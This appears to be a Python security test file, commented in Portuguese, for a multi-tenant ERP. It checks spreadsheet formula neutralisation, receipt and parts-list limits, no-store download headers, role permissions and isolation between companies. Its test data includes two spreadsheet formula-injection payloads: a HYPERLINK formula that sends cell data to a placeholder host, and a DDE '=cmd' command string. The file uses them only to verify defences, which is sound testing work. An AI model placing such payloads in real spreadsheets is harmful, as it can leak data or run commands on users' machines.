"""Segunda avaliação de segurança: planilha sem fórmula, limite de recibos, downloads sem cópia no aparelho, limite da
lista de peças; e a varredura de permissão e de empresa nas telas novas (peças, desenhos, romaneio, RNC)."""
import io
from datetime import timedelta
from decimal import Decimal

from openpyxl import Workbook, load_workbook

from erp.models import Colaborador, Despesa, Lancamento, NaoConformidade, PecaOS, Romaneio, db
from erp.services import almox, despesas, nc, producao
from erp.tenant import usar_empresa
from erp.util import desarmar_planilha, hoje
from tests.test_almox import BaseAlmox
from tests.test_producao import pdf


class TestSeguranca2(BaseAlmox):
    def test_planilha_sem_formula(self):
        wb = Workbook()
        wb.active.append(["=HYPERLINK(\"http://mal.exemplo/?\"&A2;\"clique\")", "+1+1", "normal", 10])
        b = io.BytesIO()
        desarmar_planilha(wb).save(b)
        ws = load_workbook(io.BytesIO(b.getvalue())).active
        self.assertEqual(ws["A1"].data_type, "s")
        self.assertTrue(ws["A1"].value.startswith("=HYPERLINK"))
        self.assertEqual(ws["D1"].value, 10)
        # o pacote do contador com uma conta "maliciosa"
        with usar_empresa(self.e1):
            db.session.add(Lancamento(tipo="pagar", descricao="=cmd|' /C calc'!A0", valor=Decimal("10"),
                                      vencimento=hoje(), pago_em=hoje(), valor_pago=Decimal("10")))
            db.session.commit()
            from erp.services import contador
            import zipfile
            z = zipfile.ZipFile(io.BytesIO(contador.gerar(self.e1, hoje().year, hoje().month)[0]))
            nome = next(n for n in z.namelist() if n.endswith(".xlsx"))
            wb = load_workbook(io.BytesIO(z.read(nome)))
            tipos = {c.data_type for ws in wb.worksheets for l in ws.iter_rows() for c in l if c.value is not None}
            self.assertNotIn("f", tipos)
            valores = [c.value for ws in wb.worksheets for l in ws.iter_rows() for c in l]
            self.assertTrue(any(isinstance(v, str) and v.startswith("=cmd") for v in valores))

    def test_limite_recibos(self):
        with usar_empresa(self.e1):
            c = Colaborador(nome="Técnico")
            db.session.add(c)
            db.session.flush()
            for i in range(despesas.POR_DIA):
                db.session.add(Despesa(colaborador_id=c.id, data=hoje(), categoria="outro", valor=Decimal(i + 1),
                                       arquivo_nome="r.jpg", arquivo_mime="image/jpeg", arquivo=b"x"))
            db.session.commit()
            with self.assertRaises(despesas.ErroDespesa) as e:
                despesas.lancar(c, {"valor": "50"}, ("r.pdf", b"%PDF-1.4"))
            self.assertIn("Limite", str(e.exception))

    def test_lista_de_pecas_grande(self):
        with usar_empresa(self.e1):
            o = almox.nova_os("Grande", "Ana")
            db.session.flush()
            texto = "\n".join(f"M{i}; x; 1" for i in range(producao.MAX_LINHAS + 1))
            with self.assertRaises(producao.ErroProducao):
                producao.adicionar_pecas(o, texto, ["corte"])

    def test_telas_novas(self):
        with usar_empresa(self.e1):
            for papel in ("vendedor", "financeiro", "estoquista"):
                self.usuario(papel, f"{papel}@x.com")
            o = almox.nova_os("Alvo", "Ana")
            db.session.flush()
            producao.adicionar_pecas(o, "A1; Peça; 2; 10; DE-1", ["corte", "expedicao"])
            p = PecaOS.query.one()
            producao.avancar(p, "corte", 2)
            d, _ = producao.enviar_desenho(o, {"codigo": "DE-1", "revisao": "0"}, ("a.pdf", pdf()))
            r = producao.criar_romaneio(o, {str(p.id): "1"}, {})
            x = nc.abrir("Problema teste", "processo")
            db.session.commit()
            ids = dict(oid=o.id, pid=p.id, did=d.id, rid=r.id, nid=x.id)
        # downloads da empresa não ficam guardados no aparelho
        h = self.cliente_http("um@x.com")
        for u in ("/desenho/{did}", "/romaneio/{rid}.pdf", "/os/{oid}/pecas/etiquetas.pdf"):
            res = h.get(u.format(**ids))
            self.assertEqual(res.status_code, 200, u)
            self.assertIn("no-store", res.headers.get("Cache-Control", ""), u)
            self.assertEqual(res.headers.get("X-Content-Type-Options"), "nosniff")
        # funções sem permissão não mudam nada
        posts = [("/os/{oid}/pecas", {"acao": "adicionar", "lista": "Z9; x; 1", "etapas": "corte"}),
                 ("/os/{oid}/pecas", {"acao": "avancar", "peca": "{pid}", "etapa": "expedicao", "quantidade": "1"}),
                 ("/os/{oid}/pecas", {"acao": "remover", "peca": "{pid}"}),
                 ("/os/{oid}/romaneios", {"q_{pid}": "1"}),
                 ("/romaneio/{rid}", {"acao": "cancelar"}),
                 ("/qualidade/nc/{nid}", {"acao": "cancelar", "motivo": "tentativa"})]
        for papel in ("vendedor", "financeiro", "estoquista"):
            c = self.cliente_http(f"{papel}@x.com", "senha12345")
            for u, dados in posts:
                dd = {k.format(**ids): v.format(**ids) for k, v in dados.items()}
                dd["_csrf"] = c.token
                c.post(u.format(**ids), data=dd)
        with usar_empresa(self.e1):
            self.assertEqual(PecaOS.query.count(), 1)
            self.assertEqual(producao.feito(PecaOS.query.one())["expedicao"], 1)
            self.assertEqual(Romaneio.query.one().status, "emitido")
            self.assertEqual(NaoConformidade.query.one().status, "aberta")
        # outra empresa: tudo "não encontrado"
        x = self.cliente_http("dois@x.com")
        for u in ("/os/{oid}/pecas", "/os/{oid}/desenhos", "/desenho/{did}", "/peca/{pid}", "/os/{oid}/romaneios",
                  "/romaneio/{rid}", "/romaneio/{rid}.pdf", "/romaneio/{rid}/assinatura.png", "/qualidade/nc/{nid}",
                  "/os/{oid}/pecas/etiquetas.pdf"):
            self.assertEqual(x.get(u.format(**ids)).status_code, 404, u)
